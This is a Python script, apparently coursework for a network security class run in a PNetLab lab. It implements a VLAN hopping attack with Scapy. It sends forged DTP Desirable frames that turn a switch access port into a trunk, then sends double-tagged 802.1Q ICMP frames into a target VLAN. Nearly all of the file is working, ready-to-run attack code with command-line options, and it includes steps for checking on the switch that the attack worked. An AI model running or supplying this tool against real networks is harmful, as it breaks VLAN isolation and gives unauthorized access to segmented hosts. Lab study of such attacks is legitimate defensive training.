#!/usr/bin/env python3
"""
=============================================================================
  DTP VLAN HOPPING — Convertir interfaz acceso en trunk
=============================================================================
  Autor      : Heldry Terrero
  Matricula  : 2025-0719
  Materia    : Seguridad de Redes
  Script     : HeldryTerrero_2025-0719_DTP_P1.py

  FIXES v2.0:
    - Interfaz default cambiada a eth0
    - TLV lengths corregidos
    - Domain TLV con longitud correcta
    - Modo promiscuo activado automaticamente
    - Verificacion post-ataque incluida

  USO:
    # Solo negociar trunk (DTP)
    sudo python3 HeldryTerrero_2025-0719_DTP_P1.py

    # Negociar trunk + VLAN Hopping
    sudo python3 HeldryTerrero_2025-0719_DTP_P1.py --hop --inner-vlan 10

    # VERIFICAR en el switch:
    SW2# show interfaces ethernet 0/1 trunk
    SW2# show interfaces ethernet 0/1 switchport
=============================================================================
"""

import os
import sys
import time
import signal
import struct
import argparse

try:
    from scapy.all import (Ether, LLC, SNAP, Dot1Q, IP, ICMP,
                            sendp, conf, get_if_hwaddr)
except ImportError:
    print("[!] Instalar: sudo apt install python3-scapy -y")
    sys.exit(1)

RED    = "\033[91m"
GREEN  = "\033[92m"
YELLOW = "\033[93m"
CYAN   = "\033[96m"
RESET  = "\033[0m"
BOLD   = "\033[1m"

BANNER = f"""
{RED}{BOLD}
╔══════════════════════════════════════════════════════════════╗
║       DTP VLAN HOPPING  -  Matricula: 2025-0719              ║
║     Heldry Terrero  |  Seguridad de Redes  |  PNetLab        ║
║     Interfaz: eth0  |  Acceso -> Trunk                       ║
╚══════════════════════════════════════════════════════════════╝
{RESET}"""

DTP_MULTICAST = "01:00:0c:cc:cc:cc"
IFACE_DEFAULT = "eth0"
packets_sent  = 0


def signal_handler(sig, frame):
    print(f"\n{GREEN}[+] Total paquetes enviados: {packets_sent}{RESET}")
    sys.exit(0)


def build_dtp_packet(src_mac):
    """
    Construye paquete DTP Desirable para negociar trunk.

    TLVs (Type-Length-Value):
      0x0001 Domain  : dominio VTP (vacio)
      0x0002 Status  : 0x03 = Desirable (quiero ser trunk)
      0x0003 DTPType : 0xa5 = ISL + 802.1Q
      0x0004 Neighbor: MAC del atacante

    FIX: cada TLV tiene formato Type(2) + Length(2) + Value(N)
    donde Length = 4 + len(Value)
    """
    mac_bytes = bytes(int(x, 16) for x in src_mac.split(":"))

    # Domain TLV: type=0x0001, length=4+1=5, value=0x00
    tlv_domain = struct.pack(">HHB", 0x0001, 5, 0x00)

    # Status TLV: type=0x0002, length=4+1=5, value=0x03 (Desirable)
    tlv_status = struct.pack(">HHB", 0x0002, 5, 0x03)

    # DTP Type TLV: type=0x0003, length=4+1=5, value=0xa5
    tlv_type = struct.pack(">HHB", 0x0003, 5, 0xa5)

    # Neighbor TLV: type=0x0004, length=4+6=10, value=MAC (6 bytes)
    tlv_neighbor = struct.pack(">HH", 0x0004, 10) + mac_bytes

    dtp_payload = (
        struct.pack(">B", 0x01)  # DTP version 1
        + tlv_domain
        + tlv_status
        + tlv_type
        + tlv_neighbor
    )

    pkt = (
        Ether(src=src_mac, dst=DTP_MULTICAST)
        / LLC(dsap=0xaa, ssap=0xaa, ctrl=0x03)
        / SNAP(OUI=0x00000c, code=0x2004)  # code 0x2004 = DTP
        / dtp_payload
    )
    return pkt


def build_double_tagged(src_mac, outer_vlan, inner_vlan, dst_ip, src_ip):
    """
    Frame con doble etiqueta 802.1Q para VLAN Hopping.

    El switch elimina la etiqueta outer (VLAN nativa del trunk)
    y reenvia el frame con la etiqueta inner hacia la VLAN objetivo.
    Esto permite al atacante alcanzar VLANs a las que no tiene acceso.

    outer_vlan: VLAN nativa del trunk (generalmente VLAN 1)
    inner_vlan: VLAN objetivo a la que queremos saltar
    """
    pkt = (
        Ether(src=src_mac, dst="ff:ff:ff:ff:ff:ff")
        / Dot1Q(vlan=outer_vlan, type=0x8100)  # outer tag
        / Dot1Q(vlan=inner_vlan, type=0x0800)  # inner tag
        / IP(src=src_ip, dst=dst_ip, ttl=64)
        / ICMP()
    )
    return pkt


def negotiate_trunk(iface, count, interval):
    """Fase 1: Enviar DTP Desirable para negociar trunk."""
    global packets_sent
    src_mac = get_if_hwaddr(iface)
    pkt     = build_dtp_packet(src_mac)

    print(f"{CYAN}{'─'*55}{RESET}")
    print(f"{CYAN}  FASE 1 — Negociacion DTP{RESET}")
    print(f"{CYAN}{'─'*55}{RESET}")
    print(f"  Interfaz : {iface}")
    print(f"  MAC      : {src_mac}")
    print(f"  Objetivo : Puerto SW2 eth0/1 -> modo TRUNK")
    print(f"  Paquetes : {count} DTP Desirable\n")

    for i in range(count):
        sendp(pkt, iface=iface, verbose=False)
        packets_sent += 1
        print(f"{GREEN}[+]{RESET} DTP Desirable #{i+1}/{count} enviado", end="\r")
        time.sleep(interval)

    print(f"\n\n{GREEN}[+] Negociacion DTP completada.{RESET}")
    print(f"\n{YELLOW}[*] Espera 10 segundos y verifica en SW2:{RESET}")
    print(f"    SW2# show interfaces ethernet 0/1 trunk")
    print(f"    SW2# show interfaces ethernet 0/1 switchport")
    print(f"\n{GREEN}[*] Si el puerto nego trunk veras:")
    print(f"    Administrative Mode: trunk")
    print(f"    Operational Mode: trunk{RESET}\n")


def vlan_hopping(iface, outer_vlan, inner_vlan, src_ip, dst_ip, count):
    """Fase 2: VLAN Hopping con doble etiqueta 802.1Q."""
    global packets_sent
    src_mac = get_if_hwaddr(iface)

    print(f"{CYAN}{'─'*55}{RESET}")
    print(f"{CYAN}  FASE 2 — VLAN Hopping Doble Etiqueta{RESET}")
    print(f"{CYAN}{'─'*55}{RESET}")
    print(f"  Outer VLAN (nativa) : {outer_vlan}")
    print(f"  Inner VLAN (objetivo): {inner_vlan}")
    print(f"  Destino IP          : {dst_ip}\n")

    pkt = build_double_tagged(src_mac, outer_vlan, inner_vlan, dst_ip, src_ip)

    for i in range(count):
        sendp(pkt, iface=iface, verbose=False)
        packets_sent += 1
        print(f"{GREEN}[+]{RESET} Frame doble-etiqueta #{i+1} "
              f"VLAN {outer_vlan}→{inner_vlan} -> {dst_ip}", end="\r")
        time.sleep(0.1)

    print(f"\n\n{GREEN}[+] VLAN Hopping completado.{RESET}")
    print(f"{YELLOW}[*] Abrir Wireshark en Kali para ver si")
    print(f"    los frames llegaron a VLAN {inner_vlan}{RESET}")


def run_attack(iface, count, interval, do_hop,
               outer_vlan, inner_vlan, src_ip, dst_ip):
    conf.verb = 0

    # Activar modo promiscuo
    os.system(f"ip link set {iface} promisc on 2>/dev/null")
    print(f"{GREEN}[+] Modo promiscuo activado en {iface}{RESET}\n")

    # Fase 1: Negociacion DTP
    negotiate_trunk(iface, count, interval)

    # Fase 2: VLAN Hopping (opcional)
    if do_hop:
        print(f"\n{YELLOW}[*] Iniciando VLAN Hopping en 10 segundos...")
        print(f"    (dale tiempo al switch para procesar el trunk){RESET}")
        for i in range(10, 0, -1):
            print(f"    {i}...", end="\r")
            time.sleep(1)
        print()
        vlan_hopping(iface, outer_vlan, inner_vlan, src_ip, dst_ip, count)

    print(f"\n{GREEN}{'─'*55}")
    print(f"  TOTAL PAQUETES ENVIADOS: {packets_sent}")
    print(f"{'─'*55}{RESET}")


def parse_args():
    parser = argparse.ArgumentParser(
        description="DTP VLAN Hopping - Heldry Terrero - 2025-0719",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Ejemplos:
  # Solo negociar trunk
  sudo python3 HeldryTerrero_2025-0719_DTP_P1.py

  # Negociar trunk + VLAN Hopping hacia VLAN 10
  sudo python3 HeldryTerrero_2025-0719_DTP_P1.py --hop --inner-vlan 10

  # Mas paquetes DTP
  sudo python3 HeldryTerrero_2025-0719_DTP_P1.py -c 30

VERIFICAR en el switch despues:
  SW2# show interfaces ethernet 0/1 trunk
  SW2# show interfaces ethernet 0/1 switchport
        """
    )
    parser.add_argument("-i", "--iface",    default=IFACE_DEFAULT,
                        help=f"Interfaz (default: {IFACE_DEFAULT})")
    parser.add_argument("-c", "--count",    type=int, default=15,
                        help="Paquetes DTP (default: 15)")
    parser.add_argument("--interval",       type=float, default=0.3,
                        help="Intervalo entre paquetes (default: 0.3s)")
    parser.add_argument("--hop",            action="store_true",
                        help="Ejecutar VLAN Hopping despues de negociar trunk")
    parser.add_argument("--outer-vlan",     type=int, default=1,
                        help="VLAN nativa outer (default: 1)")
    parser.add_argument("--inner-vlan",     type=int, default=10,
                        help="VLAN objetivo inner (default: 10)")
    parser.add_argument("--src-ip",         default="20.25.7.100",
                        help="IP atacante (default: 20.25.7.100)")
    parser.add_argument("--dst-ip",         default="20.25.7.10",
                        help="IP destino (default: 20.25.7.10)")
    return parser.parse_args()


if __name__ == "__main__":
    print(BANNER)
    signal.signal(signal.SIGINT, signal_handler)
    if os.geteuid() != 0:
        print(f"{RED}[!] Requiere root: sudo python3 {sys.argv[0]}{RESET}")
        sys.exit(1)
    args = parse_args()
    run_attack(args.iface, args.count, args.interval, args.hop,
               args.outer_vlan, args.inner_vlan, args.src_ip, args.dst_ip)
